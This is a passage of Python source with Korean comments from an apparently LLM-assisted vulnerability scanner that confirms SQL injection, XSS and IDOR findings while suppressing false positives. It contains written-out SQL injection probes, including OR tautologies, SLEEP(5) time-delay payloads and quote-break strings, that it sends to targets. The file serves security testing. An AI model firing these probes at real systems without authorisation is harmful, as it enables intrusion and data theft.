    """코드가 심볼릭 비교를 미리 계산해 '증거 카드'로 제시(약한 스캐폴딩; 판정은 LLM)."""
    facts: list[str] = []
    if vuln == "sqli":
        plain = [o for o in sink if o.get("value") is not None
                 and not _SQLI_SPECIAL.search(str(o.get("value")))]
        base_err = plain[0].get("db_error") if plain else None
        new_err = [o for o in sink if o.get("db_error") and not base_err]
        if new_err:
            facts.append(f"- 기준값 db_error={base_err!r}; 변형 value={new_err[0].get('value')!r} "
                         f"에서 db_error={new_err[0].get('db_error')!r} → **신규 오류**.")
        t = [o for o in sink if o.get("value") and "1=1" in str(o["value"])]
        f = [o for o in sink if o.get("value") and "1=2" in str(o["value"])]
        if t and f:
            diff = abs((t[0].get("length") or 0) - (f[0].get("length") or 0))
            facts.append(f"- 참(1=1) length={t[0].get('length')} vs 거짓(1=2) "
                         f"length={f[0].get('length')} → 차이 {diff}.")
        if len(plain) >= 2:
            facts.append(f"- 기준값 안정성: length {plain[0].get('length')} vs "
                         f"{plain[1].get('length')} (가까우면 안정).")
        hi = [(o.get("value"), o.get("elapsed_ms")) for o in sink if o.get("value")
              and re.search(r"sleep\(\s*[1-9]", str(o["value"]), re.I)]
        lo = [o.get("elapsed_ms") for o in sink if o.get("value")
              and re.search(r"sleep\(\s*0", str(o["value"]), re.I)]
        if hi:
            facts.append(f"- SLEEP 지연 {hi} vs 대조(SLEEP0/기준) {lo or '기준값'}.")
    elif vuln == "xss":
        ex = [o.get("prefix") for o in sink if o.get("executed")]
        facts.append(f"- executed=true 인 prefix: {ex or '없음'}.")
    elif vuln == "idor":
        def _last(acc):
            m = [o for o in sink if o.get("account") == acc]
            return m[-1] if m else None
        atk, vic, anon, own = (_last("attacker"), _last("victim"),
                               _last("anon"), _last("owner"))
        for lab, o in (("attacker=공격자가 피해자객체 교차요청", atk),
                       ("victim=피해자 본인 원본", vic),
                       ("anon=미인증", anon),
                       ("owner=공격자 자기객체", own)):
            if o:
                facts.append(f"- {lab}: status={o.get('status')} length={o.get('length')}.")
        # 파생1(교차): 공격자 교차요청이 피해자 원본과 같은 데이터인가 — 코드가 차이 계산
        if atk and vic:
            d = abs((atk.get("length") or 0) - (vic.get("length") or 0))
            facts.append(f"- [교차] attacker status={atk.get('status')}, attacker↔victim "
                         f"length 차이={d} → status=200 이고 차이 작아야 '피해자 데이터 접근' 성립.")
        # 파생2(공개가드): 미인증도 같으면 공개 데이터라 IDOR 아님 — 가장 흔한 오탐원
        if anon and vic:
            da = abs((anon.get("length") or 0) - (vic.get("length") or 0))
            pub = anon.get("status") == 200 and da < 60
            facts.append(f"- [공개가드] anon status={anon.get('status')}, anon↔victim length 차이={da} "
                         f"→ 미인증도 200+유사면 **공개 데이터=IDOR 아님**"
                         f"{' (지금 공개로 보임 → 기각 쪽)' if pub else ''}.")
        # 파생3(own가드): 공격자 자기객체 본문이 피해자와 동일 → 빈/같은 레코드라 교차 아님
        if own and vic:
            same = own.get("body_excerpt", "\x00a") == vic.get("body_excerpt", "\x00b")
            facts.append(f"- [own가드] 공격자 자기객체 본문이 피해자객체와 "
                         f"{'동일' if same else '상이'} → 동일하면 빈/같은 레코드=교차 아님"
                         f"{' (지금 동일 → 기각 쪽)' if same else ''}.")
    return "\n".join(facts) if facts else "(계산된 증거 없음)"


def _reconfirm_time_delay(raw_reg: ToolRegistry, verbose: bool) -> bool:
    """time-delay 결정론 재확인 — 단발 측정 노이즈 차단(0-FP).

    SLEEP(0) 대조군과 SLEEP(5)를 **각각 반복** 측정해, 두 SLEEP(5) 모두 대조군보다 지연이
    sleep 값에 비례(≥3.5s)해 **재현**될 때만 참. 네트워크/부하 스파이크는 한 번만 높아 기각된다.
    bound sql_probe(value) 도구를 재호출(인증 쿠키는 도구에 이미 바인딩됨)."""
    def ms(payload: str) -> int:
        try:
            r = raw_reg.call("sql_probe", {"value": payload})
            return int(r.get("elapsed_ms", 0)) if isinstance(r, dict) and "error" not in r else 0
        except Exception:  # noqa: BLE001
            return 0
    ctrl = [ms("1 AND SLEEP(0)"), ms("1' AND SLEEP(0)-- -")]
    c = min([x for x in ctrl if x] or [0])
    hi = [ms("1 AND SLEEP(5)"), ms("1' AND SLEEP(5)-- -")]
    ok = all(h - c >= 3000 for h in hi) and min(hi) >= 3500   # 둘 다 재현 + 5s에 근접
    if not ok:
        # 파생 테이블형(행 무관 1회 실행) — 같은 페이로드를 **2회** 재현해야 참(단발 스파이크 기각).
        dt = "1' AND (SELECT 1 FROM (SELECT SLEEP(5))x)-- -"
        hi2 = [ms(dt), ms(dt)]
        if all(h - c >= 3000 for h in hi2) and min(hi2) >= 3500:
            ok, hi = True, hi2
    if verbose and not ok:
        print(f"    [time-delay 재확인 실패→기각] SLEEP(5) {hi}ms vs 대조 {c}ms (단발 노이즈)")
    return ok


def _reconfirm_boolean(raw_reg: ToolRegistry, verbose: bool) -> bool:
    """boolean-diff 결정론 재확인 — 페이지 자연변동(drift/jitter)을 참/거짓 길이차로 오판하는 FP 차단.

    같은 값(1)을 2회 보내 **jitter**(요청마다 변하는 폭 — 타임스탬프·카운터·토큰)를 재고, 참(1=1)·
    거짓(1=2) 길이차가 jitter 를 **크게(×3, 최소 80) 넘고 2회 재현**될 때만 참. 단조증가/흔들리는
    페이지는 참거짓차 ≈ jitter 라 기각된다. bound sql_probe(value) 재호출(쿠키 바인딩됨)."""
    def ln(v: str) -> int:
        try:
            r = raw_reg.call("sql_probe", {"value": v})
            return int(r.get("length", 0)) if isinstance(r, dict) and "error" not in r else 0
        except Exception:  # noqa: BLE001
            return 0
    jitter = abs(ln("1") - ln("1"))
    plain = ln("1")
    t1, f1 = ln("1 AND 1=1"), ln("1 AND 1=2")
    t2, f2 = ln("1 AND 1=1"), ln("1 AND 1=2")
    d1, d2 = abs(t1 - f1), abs(t2 - f2)
    # 진짜 SQL boolean: 참(AND 1=1)은 no-op → 평범값과 유사(평범≈참), 거짓만 달라짐. eval/계산/
    # 템플릿 페이지는 식 전체를 변환해 평범≠참 → 기각. + 참거짓차가 jitter 를 크게 넘고 재현.
    plain_true_ok = abs(plain - t1) <= max(50, jitter * 2)
    ok = (plain_true_ok and min(d1, d2) > max(80, jitter * 3)
          and abs(d1 - d2) <= max(40, jitter))
    if verbose and not ok:
        print(f"    [boolean 재확인 실패→기각] 평범={plain} 참={t1} 거짓={f1} (차 {d1}·{d2}, jitter {jitter}) "
              f"→ {'평범≠참(변환/eval)' if not plain_true_ok else '변동/비재현'}")
    return ok


# 기본 OR-항진식 쌍(LLM 미사용/보강용). 참/거짓은 **동일 길이**(끝 1↔2)라 길이차=데이터차(반사 FP 차단).
# AND 전용 원자(_atom_check boolean)가 못 뒤집는 **빈 기준**(예: [])을 OR 로 깨 블라인드 SQLi 를 건진다.
_OR_PAIRS = [
    ("string",         "1' OR '1'='1",      "1' OR '1'='2"),
    ("string-comment", "1' OR '1'='1' -- ", "1' OR '1'='2' -- "),
    ("numeric",        "1 OR 1=1",          "1 OR 1=2"),
    ("paren-string",   "1') OR ('1'='1",    "1') OR ('1'='2"),
]


def _reconfirm_boolean_pair(raw_reg: ToolRegistry, true_p: str, false_p: str,
                            verbose: bool, ctx: str = "") -> str:
    """일반 boolean-쌍 오라클(AND·OR 양 체제·반사안전) — "수치비교는 코드" 원칙의 확장.

    base/참/거짓을 직접 sql_probe 로 2회씩 재서, **참·거짓이 jitter 를 넘어 재현적으로 다르고**
    + **참·거짓 중 정확히 하나만 기준과 같을 때**(XOR, 비대칭)만 확정. 비대칭이 핵심:
      - AND 체제: 참(1=1)=no-op≈기준, 거짓(1=2)만 달라짐.
      - OR  체제: 거짓(1=2)=no-op≈기준, 참(1=1)만 전체 반환(빈 기준 [] → 전체덤프).
    반사(참·거짓 동일길이 → 차≈0)·양쪽 에러(둘 다 기준과 다름 → XOR 실패)는 기각 → 0-FP.
    확정 시 reason, 아니면 ""(bound sql_probe 재호출, 쿠키 바인딩됨)."""
    def ln(v: str):
        try:
            r = raw_reg.call("sql_probe", {"value": v})
            if isinstance(r, dict) and "error" not in r:
                return int(r.get("length", 0))
        except Exception:  # noqa: BLE001
            return None
        return None
    b1, b2 = ln("1"), ln("1")
    if not b1 or not b2:
        return ""
    base, jitter = b1, abs(b1 - b2)
    t1, f1 = ln(true_p), ln(false_p)
    t2, f2 = ln(true_p), ln(false_p)
    if None in (t1, f1, t2, f2):
        return ""
    d1, d2 = abs(t1 - f1), abs(t2 - f2)
    thr = max(80, jitter * 3)                       # 참거짓차가 변동폭을 크게 넘어야
    tol = max(50, jitter * 2)                        # 기준과 '같음' 허용오차
    diff_ok = min(d1, d2) > thr and abs(d1 - d2) <= max(60, jitter * 2)   # 재현적 차등
    true_match = abs(t1 - base) <= tol and abs(t2 - base) <= tol
    false_match = abs(f1 - base) <= tol and abs(f2 - base) <= tol
    ok = diff_ok and (true_match != false_match)     # XOR: 정확히 하나만 기준과 같음(비대칭)
    if verbose:
        print(f"    [boolean-pair {'확정' if ok else '기각'}] {ctx} base={base} "
              f"참={t1}/{t2} 거짓={f1}/{f2} jitter={jitter} "
              f"(참≈기준={true_match} 거짓≈기준={false_match})")
    if ok:
        changer = "참(OR 항진식 류)" if false_match else "거짓"
        return (f"boolean 참/거짓 차등 len {t1} vs {f1}(기준 {base}, {ctx}) — "
                f"{changer} 조건만 결과 변화 → 조건이 쿼리 제어(블라인드 SQLi)")
    return ""


def _boolean_pair_rescue(raw_reg: ToolRegistry, model: str, verbose: bool,
                         use_llm: bool = True, found: dict | None = None) -> tuple[str, str]:
    """탐지 구제 — 결정론 atom·컨텍스트깨짐이 음성인 **블라인드 boolean SQLi** 를 건진다.

    LLM 이 기준 컨텍스트를 보고 참/거짓 쌍을 **제안**(recall, 모델 주도)하고, 코드 오라클
    (_reconfirm_boolean_pair)이 **확정**(precision, 0-FP). AND 전용 원자가 못 뒤집는 빈-기준
    OR-항진식(예: bWAPP sqli_10-2 — `[]` → `' OR '1'='1` 전체덤프)까지 커버. (signal, reason)|("","").
    기본 OR-쌍을 먼저(싸고 결정론), 음성이면 LLM 제안으로 롱테일(비표준 컨텍스트) 확장."""
    tried: set = set()

    def _scan(pairs) -> tuple[str, str]:
        for ctx, tp, fp in pairs:
            if (tp, fp) in tried:
                continue
            tried.add((tp, fp))
            reason = _reconfirm_boolean_pair(raw_reg, tp, fp, verbose, ctx)
            if reason:
                if found is not None:      # 검증 단계 재프로브가 같은 쌍을 다시 쏠 수 있게 보관
                    found["pair"] = [tp, fp]
                return "boolean-diff", reason
        return "", ""

    sig, reason = _scan(_OR_PAIRS)                    # ① 기본 OR-쌍(결정론 보강·오라클 완성)
    if sig:
        return sig, reason
    if not use_llm:
        return "", ""
    try:                                             # ② LLM 제안(모델 주도, 롱테일)
        from ..agent.poc_advisor import LLMPoCAdvisor
        adv = LLMPoCAdvisor(model=model, verbose=verbose)
        if not adv.available():
            return "", ""
        summary = ""
        try:
            r = raw_reg.call("sql_probe", {"value": "1"})
            if isinstance(r, dict) and "error" not in r:
                summary = (f"length={r.get('length')}, "
                           f"excerpt={str(r.get('body_excerpt', ''))[:80]!r}")
        except Exception:  # noqa: BLE001
            pass
        llm_pairs = adv.propose_boolean_probes(summary)
    except Exception:  # noqa: BLE001
        return "", ""
    return _scan(llm_pairs)


def _db_error_novel(sink: list) -> bool:
    """db_error 신규성 재확인 — 기준값(평범)엔 없던 오류가 특수문자 변형에서 **새로** 나타남.

    응답에 상존하는 ambient DB 문자열(예: bWAPP 내비 'SQL Injection (SQLite)' 링크)이 기준값에도
    매칭돼 생기는 오탐을 차단한다. _atom_check 의 db_error 노벨티 가드(e != base_err)와 **동일 규칙**을
    순수 scaffold 경로에도 대칭으로 적용 — time-delay·boolean 은 _reconfirm_* 코드 백스톱이 있으나
    db_error 만 없어, 7b 가 상존 문자열을 주입오류로 오판하면 그대로 통과하던 공백을 메운다.
    """
    plain = [o for o in sink if o.get("value") is not None
             and not _SQLI_SPECIAL.search(str(o.get("value")))]
    if not plain:
        # 깨끗한 기준 프로브가 전혀 없음(모든 값이 특수문자) → 차등(신규성) 판단 불가 → 확정 안 함.
        # 'base_err=None'을 '오류 없음'이 아니라 '기준 부재'로 구분: ambient DB문자열이 모든
        # 프로브에 동일하게 박힌 페이지(예: commandi_blind.php 의 내비 'SQLite' 링크)를 전부
        # '신규'로 보던 사각을 메운다. (기준이 '있고' 오류만 없던 정당 error-based 는 아래서 유지.)
        return False
    base_err = plain[0].get("db_error")
    for o in sink:
        e = o.get("db_error")
        if e and e != base_err and _SQLI_SPECIAL.search(str(o.get("value", ""))):
            return True
    return False


def _reconfirm_context_break(raw_reg: ToolRegistry, verbose: bool,
                             breakers: "list | None" = None) -> "dict | None":
    """문자열-리터럴 컨텍스트 주입을 break/repair 대칭으로 결정론 확정(0-FP) + 어느 컨텍스트인지 발견.

    각 브레이커(비균형 ' 또는 ")가 쿼리를 깨 기준과 크게 달라지고(길이 급변 **또는** 신규 db_error),
    균형 이스케이프('' 또는 "")로 **기준에 복구**되면 그 컨텍스트로 주입이 문법에 닿은 것으로 확정.
    깨짐·복구를 각 2회 재현해 단발 변동 차단. 복구 대칭이 0-FP 핵심: 단순 입력거부/WAF 는 균형
    이스케이프로도 기준 복귀하지 않는다. 홑따옴표 하나만 보던 옛 _reconfirm_quotebreak 의 일반화 —
    홑·겹따옴표 양쪽 + 길이/오류 두 채널로 에러텍스트가 눌린 LIKE/문자열 SQLi 를 '수치비교는 코드'
    원칙대로 확정. 확정 시 {breaker,break,repair,reason} 반환, 아니면 None.
    bound sql_probe(value) 재호출(쿠키 바인딩됨)."""
    def probe(v: str, raw: bool = False) -> "tuple[int, object]":
        try:
            args = {"value": v}
            if raw:
                args["raw_encoded"] = True
            r = raw_reg.call("sql_probe", args)
            if not isinstance(r, dict) or "error" in r:
                return 0, None
            return int(r.get("length", 0)), r.get("db_error")
        except Exception:  # noqa: BLE001
            return 0, None
    base1, berr1 = probe("1")
    base2, _ = probe("1")
    if not base1 or not base2:
        return None
    base = base1
    jitter = abs(base1 - base2)
    big = max(200, int(base * 0.3))
    tol = max(80, jitter * 2, int(base * 0.05))
    for name, brk, rep, raw in (breakers or _CTX_BREAKERS):
        b1, eb1 = probe("1" + brk, raw); r1, er1 = probe("1" + rep, raw)
        b2, eb2 = probe("1" + brk, raw); r2, er2 = probe("1" + rep, raw)
        bd1, bd2 = abs(base - b1), abs(base - b2)
        rd1, rd2 = abs(base - r1), abs(base - r2)
        len_break = bd1 >= big and bd2 >= big                     # 길이 급변 2회
        err_break = bool(eb1 and eb1 != berr1) and bool(eb2 and eb2 != berr1)  # 신규 오류 2회
        broke = len_break or err_break
        recov = (rd1 <= tol and rd2 <= tol                        # 길이 기준 복귀 2회
                 and (not er1 or er1 == berr1)                    #  + 신규오류 소멸 2회
                 and (not er2 or er2 == berr1))
        # 길이로 깨진 경우만 깨짐폭 안정 요구(비재현 변동 차단); 오류로 깨진 경우는 생략
        stable = (abs(bd1 - bd2) <= max(150, jitter * 3)) if len_break else True
        if broke and recov and stable:
            ch = "길이" if len_break else "오류"
            if verbose:
                print(f"    [context-break 확정] {name}({ch}): base={base} "
                      f"brk={b1}/{b2} rec={r1}/{r2} err={eb1}")
            return {"breaker": name, "break": brk, "repair": rep,
                    "reason": f"{name} 컨텍스트 깨짐/복구({ch}) len {base}→{b1}·복구 {r1}"}
    if verbose:
        print(f"    [context-break 없음] base={base}/{base2} jitter={jitter} big={big}")
    return None


def _reconfirm_quotebreak(raw_reg: ToolRegistry, verbose: bool) -> bool:
    """하위호환 bool 래퍼 — 일반화된 _reconfirm_context_break(홑·겹따옴표 break/repair)로 위임."""
    return _reconfirm_context_break(raw_reg, verbose) is not None


def _apply_atom(vuln: str, sink: list, raw_reg: ToolRegistry, verbose: bool) -> tuple[str, str]:
    """_atom_check + 수치신호(time-delay·boolean·quote-break) 결정론 재확인(노이즈/변동 백스톱). 실패 시 음성."""
    sig, reason = _atom_check(vuln, sink)
    if sig == "time-delay" and not _reconfirm_time_delay(raw_reg, verbose):
        return "", ""        # 단발 SLEEP 노이즈 → 기각(재현 안 됨)
    if sig == "boolean-diff" and not _reconfirm_boolean(raw_reg, verbose):
        return "", ""        # 페이지 drift/jitter → 기각(참거짓차가 변동폭과 구분 안 됨)
    if sig == "quote-break" and not _reconfirm_quotebreak(raw_reg, verbose):
        return "", ""        # 입력거부/자연변동 → 기각(''로 기준 복구 안 되거나 비재현)
    return sig, reason


def _idor_hard_veto(sink: list) -> str:
    """IDOR longtail 투표 전 **코드 거부권**: 배제 가드가 수치로 성립하면 투표 없이 기각.

    증거 카드에 "[공개가드] 공개로 보임 → 기각 쪽"을 적어 줘도 약한 모델(qwen)은 3/3 으로
    cross-access 를 냈다(Juice 공개 리뷰·상품 GET, 2026-12-20 재실험). 공개 여부·자기객체 동일은
    의미판단이 아니라 수치 비교라 "수치비교는 코드" 원칙대로 코드가 결정한다. LLM 투표는 이 가드가
    성립하지 않는 longtail(길이 차가 크거나 가드 계정 관측이 불완전한 경우)에만 남는다.
    반환: 기각 사유(빈 문자열이면 거부권 없음).
    """
    def _last(acc):
        m = [o for o in sink if o.get("account") == acc]
        return m[-1] if m else None
    vic, anon, own = _last("victim"), _last("anon"), _last("owner")
    if vic and anon and anon.get("status") == 200 \
            and abs((anon.get("length") or 0) - (vic.get("length") or 0)) < 60:
        return "공개가드: 미인증도 200+피해자와 유사 → 공개 데이터"
    if vic and own and own.get("status") == 200 \
            and own.get("body_excerpt", "\x00a") == vic.get("body_excerpt", "\x00b"):
        return "own가드: 공격자 자기객체 본문이 피해자객체와 동일 → 교차 아님"
    return ""


def _judge_verdict(vuln: str, sink: list, raw_reg: ToolRegistry, model: str,
                   llm_said: dict, verbose: bool) -> dict:
    """arm(_JUDGE_MODE) 별 최종 판정. 같은 sink → 다른 판정자. source 로 어떤 arm 인지 표기."""
    mode = _JUDGE_MODE
    # IDOR 교차접근: atom(결정론 교차비교+가드)이 확정 가능한 부분집합은 0FP 로 확정한다. 단 atom 이
    # **음성**인 longtail(가드 증거 불완전·정책/관계 의존 후보)은 과거 침묵 드롭 또는 near-miss(의심)
    # 로만 처리돼 리콜 공백이었다. 사용자 지시([[recall-over-0fp]]): atom 음성 idor longtail 을
    # scaffold(증거카드+N=3 자기일관성 투표)로 판정 승격한다 — 확정(atom 양성)은 결정론 유지(0FP
    # 부분집합 보존), **음성만** LLM 투표(리콜↑, FP 위험은 _JUDGE_SYS['idor'] 기각 가드가 억제).
    # (명시적 --judge atom 모드이거나 sink 부재면 승격 없이 결정론 그대로.)
    if vuln == "idor":
        sig, reason = _apply_atom("idor", sink, raw_reg, verbose)
        if sig or mode == "atom" or not sink:
            return {"vulnerable": bool(sig), "signal": sig, "reason": reason, "source": "atom"}
        veto = _idor_hard_veto(sink)
        if veto:
            if verbose:
                print(f"    [IDOR 코드 거부권] {veto} → 투표 없이 기각")
            return {"vulnerable": False, "signal": "", "reason": veto, "source": "atom(veto)"}
        card = _evidence_card("idor", sink)
        v = _llm_vote("idor", sink, model, _SELF_CONSISTENCY_N, verbose, card=card)
        return {"vulnerable": v["vulnerable"], "signal": v["signal"],
                "reason": v["reason"], "source": "llm-scaffold(idor-longtail)"}
    if mode == "atom" or not sink:
        sig, reason = _apply_atom(vuln, sink, raw_reg, verbose)
        return {"vulnerable": bool(sig), "signal": sig, "reason": reason, "source": "atom"}
    allowed = _ALLOWED_SIGNALS.get(vuln, [])
    if mode == "llm":                                    # 나이브: 7b conclude 그대로
        said = bool(llm_said.get("vulnerable"))
        sig = llm_said.get("signal") if llm_said.get("signal") in allowed \
            else (allowed[0] if said and allowed else "")
        return {"vulnerable": said, "signal": sig,
                "reason": llm_said.get("reason") or "", "source": "llm-raw"}
    if mode == "llm_scaffold":                           # 기본=순수 scaffold(executed 포함 전부 LLM 투표)
        # (옵션 _ATOM_GATE) 코드(atom)가 확정 신호(executed/db_error/boolean-diff/time-delay)를
        # 내는 지점을 LLM 없이 먼저 확정 — window 마커 HIT·신규 db_error 는 '판단'이 아니라
        # '관측'이라 탐지기급 신뢰도로 둔다. 기본 False(순수 scaffold): executed 포함 전부 투표로.
        if _ATOM_GATE:
            sig, reason = _apply_atom(vuln, sink, raw_reg, verbose)
            if sig:
                if verbose:
                    print(f"    [scaffold] atom 게이트 확정 신호 → 결정론 유지: {sig}")
                return {"vulnerable": True, "signal": sig, "reason": reason, "source": "atom"}
        # 컨텍스트 깨짐/복구(break/repair)는 순수 구조측정이라 "수치비교는 코드" 원칙상 LLM 투표 없이
        # 결정론으로 확정한다(db_error 와 동급 error-based). 에러 텍스트가 눌린 LIKE/문자열 SQLi(예:
        # bWAPP sqli_4 — 바'로 깨짐·''로 복구)를 복구 가드로 0-FP 확정. **선제 실행**: atom4/LLM 제안을
        # 기다리지 않고 전 채널(홑·겹따옴표 + 와이드바이트·이중인코딩)을 직접 돌려, 평범 따옴표가
        # addslashes/필터로 눌려 atom4 가 후보조차 못 내는 인코딩-전용 주입까지 도달한다. 복구 대칭
        # 가드라 음성 타깃은 전 채널 None → 추가 FP 없음(db_error·숫자불리언이 걸릴 타깃은 아래 투표서 처리).
        if vuln == "sqli":
            _ctx = _reconfirm_context_break(raw_reg, verbose)
            if _ctx:
                return {"vulnerable": True, "signal": "quote-break",
                        "source": f"scaffold(context-break:{_ctx['breaker']})",
                        "reason": _ctx["reason"]}
            # boolean-쌍 구제: AND 전용 원자·컨텍스트깨짐이 음성인 **블라인드 boolean SQLi** 를
            # LLM 제안 프로브 + 코드 오라클로 건진다(0-FP). 빈 기준([]) OR-항진식 전체덤프
            # (bWAPP sqli_10-2 류) — AND 는 빈 기준을 못 뒤집어 atom3 가 통째로 놓치던 공백.
            _bfound: dict = {}
            _bsig, _breason = _boolean_pair_rescue(raw_reg, model, verbose, found=_bfound)
            if _bsig:
                return {"vulnerable": True, "signal": _bsig,
                        "source": "scaffold(boolean-pair:llm-proposed+oracle)",
                        "reason": _breason, "bool_pair": _bfound.get("pair")}
        # 순수 scaffold(또는 atom 게이트 음성 longtail): 증거카드 + N=3 자기일관성 투표로 LLM 판정.
        card = _evidence_card(vuln, sink)
        v = _llm_vote(vuln, sink, model, _SELF_CONSISTENCY_N, verbose, card=card)
        # 신뢰 신호 우선(코드): LLM 이 '취약'을 투표했으면, LLM 이 고른 신호가 무엇이든 **신규
        # db_error(기준 대비 새 오류)가 sink 에 있으면 그걸로 확정**한다. db_error 는 재현이 가장
        # 안정적인 신호인데, LLM 이 같은 sink 의 SLEEP 지연을 보고 time-delay 로 투표→그게 jitter 로
        # 기각되면 solid 한 db_error 를 통째로 놓치던 공백을 메운다("신호 선택도 수치는 코드").
        # 실측(DVWA /vulnerabilities/sqli/?id): 기준 'mysql' vs 주입 'sql syntax' → 신규. 신규성
        # 가드(기준과 다른 오류 + 깨끗한 기준 존재)라 ambient-문자열 0-FP 는 유지.
        if v.get("vulnerable") and vuln == "sqli" and _db_error_novel(sink):
            return {"vulnerable": True, "signal": "db_error",
                    "source": "llm-scaffold(db_error확정)",
                    "reason": "LLM 취약 투표 + 신규 db_error(기준 대비 새 오류) 결정론 확인"}
        # time-delay·boolean 은 순수 수치신호 → LLM 투표로 확정 금지("수치비교는 코드"). 결정론
        # 재확인(반복·재현)을 통과해야만 유지, 아니면 기각(노이즈/페이지변동 FP 차단).
        if v.get("vulnerable") and v.get("signal") == "time-delay" \
                and not _reconfirm_time_delay(raw_reg, verbose):
            return {"vulnerable": False, "signal": "", "source": "llm-scaffold(time-reject)",
                    "reason": "LLM 투표 time-delay → 결정론 재확인 실패(단발 노이즈) → 기각"}
        if v.get("vulnerable") and v.get("signal") in ("boolean-diff", "boolean-based") \
                and not _reconfirm_boolean(raw_reg, verbose):
            return {"vulnerable": False, "signal": "", "source": "llm-scaffold(bool-reject)",
                    "reason": "LLM 투표 boolean → 결정론 재확인 실패(페이지 변동/eval) → 기각"}
        # quote-break 도 순수 구조측정(바'로 깨짐·''로 복구)이라 "수치비교는 코드". 위 951~955 는
        # **코드(_atom_check)**가 제안한 quote-break 만 재확인 게이트를 통과시켰고, 여기 fallthrough 는
        # **LLM**이 직접 signal="quote-break" 로 투표한 경우를 재확인 없이 그대로 통과시켜 비대칭 FP 가
        # 샜다(실측: bWAPP security_level 히든필드 — 깨짐 0 인데 7b 가 응답변동 보고 quote-break 투표).
        # time-delay·boolean 과 동일하게, LLM 이 고른 quote-break 도 결정론 복구 가드를 통과해야만 유지.
        if v.get("vulnerable") and v.get("signal") == "quote-break" \
                and not _reconfirm_quotebreak(raw_reg, verbose):
            return {"vulnerable": False, "signal": "", "source": "llm-scaffold(quote-reject)",
                    "reason": "LLM 투표 quote-break → 결정론 재확인 실패(''로 기준 복구 안 됨/비재현) → 기각"}
        # db_error 는 '응답에 DB오류 문자열 존재'라 **차등(신규성)**으로만 의미가 있는데 순수 scaffold
        # 엔 코드 백스톱이 없었다(time/boolean 과 비대칭). 기준값에도 있는 상존 문자열(내비 'SQLite'
        # 등)을 7b 가 주입오류로 오판하는 FP 차단 — 신규성 재확인 실패 시 기각("심볼릭 비교는 코드").
        if v.get("vulnerable") and v.get("signal") in ("db_error", "error-based") \
                and not _db_error_novel(sink):
            return {"vulnerable": False, "signal": "", "source": "llm-scaffold(dberr-reject)",
                    "reason": "LLM 투표 db_error → 기준값에도 존재(ambient DB문자열)/신규성 없음 → 기각"}
        return {"vulnerable": v["vulnerable"], "signal": v["signal"],
                "reason": v["reason"], "source": "llm-scaffold"}
    if mode == "llm_hybrid":                             # 자기일관성 + 적대검증(정성신호에만)
        v = _llm_vote(vuln, sink, model, _SELF_CONSISTENCY_N, verbose)
        if not v["vulnerable"]:
            return {"vulnerable": False, "signal": "", "reason": v.get("reason") or "",
                    "source": "llm-hybrid(vote-no)"}
        # 적대검증은 코드가 못 하는 '의미판단'(공개데이터?·실행가능?)에만. 정량/이진은 투표로 확정.
        if v["signal"] in _QUALITATIVE_SIGNALS:
            upheld, adv = _llm_adversarial(vuln, v["signal"], raw_reg, model, verbose)
            if not upheld:
                return {"vulnerable": False, "signal": "", "reason": f"적대검증 기각: {adv}"[:200],
                        "source": "llm-hybrid(adv-refuted)"}
            return {"vulnerable": True, "signal": v["signal"],
                    "reason": f"{v['reason']} [vote {v['votes']}, 정성 적대검증 유지]"[:200],
                    "source": "llm-hybrid"}
        return {"vulnerable": True, "signal": v["signal"],
                "reason": f"{v['reason']} [vote {v['votes']}, 정량=투표확정]"[:200],
                "source": "llm-hybrid"}
    # llm_verify(순수): 자기일관성 다수결 + 적대적 검증(모든 신호에)
    v = _llm_vote(vuln, sink, model, _SELF_CONSISTENCY_N, verbose)
    if not v["vulnerable"]:
        return {"vulnerable": False, "signal": "", "reason": v.get("reason") or "",
                "source": "llm-verify(vote-no)"}
    upheld, adv_reason = _llm_adversarial(vuln, v["signal"], raw_reg, model, verbose)
    if not upheld:
        return {"vulnerable": False, "signal": "", "reason": f"적대검증 기각: {adv_reason}"[:200],
                "source": "llm-verify(adv-refuted)"}
    return {"vulnerable": True, "signal": v["signal"],
            "reason": f"{v['reason']} [vote {v['votes']}, 적대검증 유지]"[:200],
            "source": "llm-verify"}


def _dig_expert(vuln: str, raw_reg: ToolRegistry, prompt: str, goal: str,
                model: str, max_steps: int, verbose: bool, seed: bool = False,
                time_limit_s: int = 150) -> dict:
    """7b 가 raw 도구로 적응 탐색하고 판정. seed=True 면 표준 프로브를 먼저 깔아 데이터 제공.
    seed=False(LLM-probe 모드) 면 고정 배터리 없이 LLM 이 프로브를 전부 스스로 생성 → 코드 판정."""
    verdict = {"called": False, "vulnerable": False, "signal": "", "reason": ""}
    sink: list = []
    for _name, _tool in list(raw_reg._tools.items()):   # 관측 기록(근거)
        _orig = _tool.fn

        def _w(*a, _orig=_orig, _name=_name, **k):
            r = _orig(*a, **k)
            if isinstance(r, dict) and "error" not in r:
                sink.append({"tool": _name, **r})
            return r

        _tool.fn = _w

    if seed:   # 날것 모드: 표준 프로브 시드 → sink 기록 + goal 에 데이터 제공
        for _tn, _ta in _SEED_PROBES.get(vuln, []):
            try:
                raw_reg.call(_tn, _ta)
            except Exception:  # noqa: BLE001
                pass
        if sink:
            goal = goal + "\n\n[시드 관측 — 이 데이터로 판정하라]\n" + _seed_summary(sink)

    # conclude: 비-agent 모드의 '자기선언'(llm_said; scaffold 에선 무시). agent-confirm 에선 등록 안 함
    # — LLM 이 confirm(결정론 ground-truth)만으로 판정을 운전하게 한다.
    if not _AGENT_CONFIRM:
        @raw_reg.register(
            name="conclude",
            description="조사를 마치면 한 번 호출해 최종 판정을 남겨라(그 뒤 종료).",
            parameters={"type": "object", "properties": {
                "vulnerable": {"type": "boolean"},
                "signal": {"type": "string", "enum": _ALLOWED_SIGNALS.get(vuln, [])},
                "reason": {"type": "string"}},
                "required": ["vulnerable"]},
        )
        def conclude(vulnerable: Any, signal: str = "", reason: str = "") -> dict:
            verdict.update(called=True, vulnerable=bool(vulnerable),
                           signal=str(signal or ""), reason=str(reason or ""))
            return {"recorded": True}

    confirm_state = {"calls": 0, "hit": None}
    if _AGENT_CONFIRM:   # A: confirm = load-bearing. finding 은 LLM 이 confirm 을 호출해 vulnerable=true
        #                    를 받았을 때만 확정(루프끝 무조건 판정 없음) → 'LLM 이 도구로 확정'을 실측.
        @raw_reg.register(
            name="confirm",
            description=("지금까지 관측으로 결정론 확정 판정을 실행한다(오라클/증거카드 N=3 투표). "
                         "{vulnerable, signal} 반환. vulnerable=false 면 다른 페이로드/각도로 더 "
                         "프로브하고 다시 호출. 이 도구가 취약을 반환해야만 확정이다."),
            parameters={"type": "object", "properties": {}},
        )
        def confirm() -> dict:
            confirm_state["calls"] += 1
            jv = _judge_verdict(vuln, sink, raw_reg, model, {}, verbose)
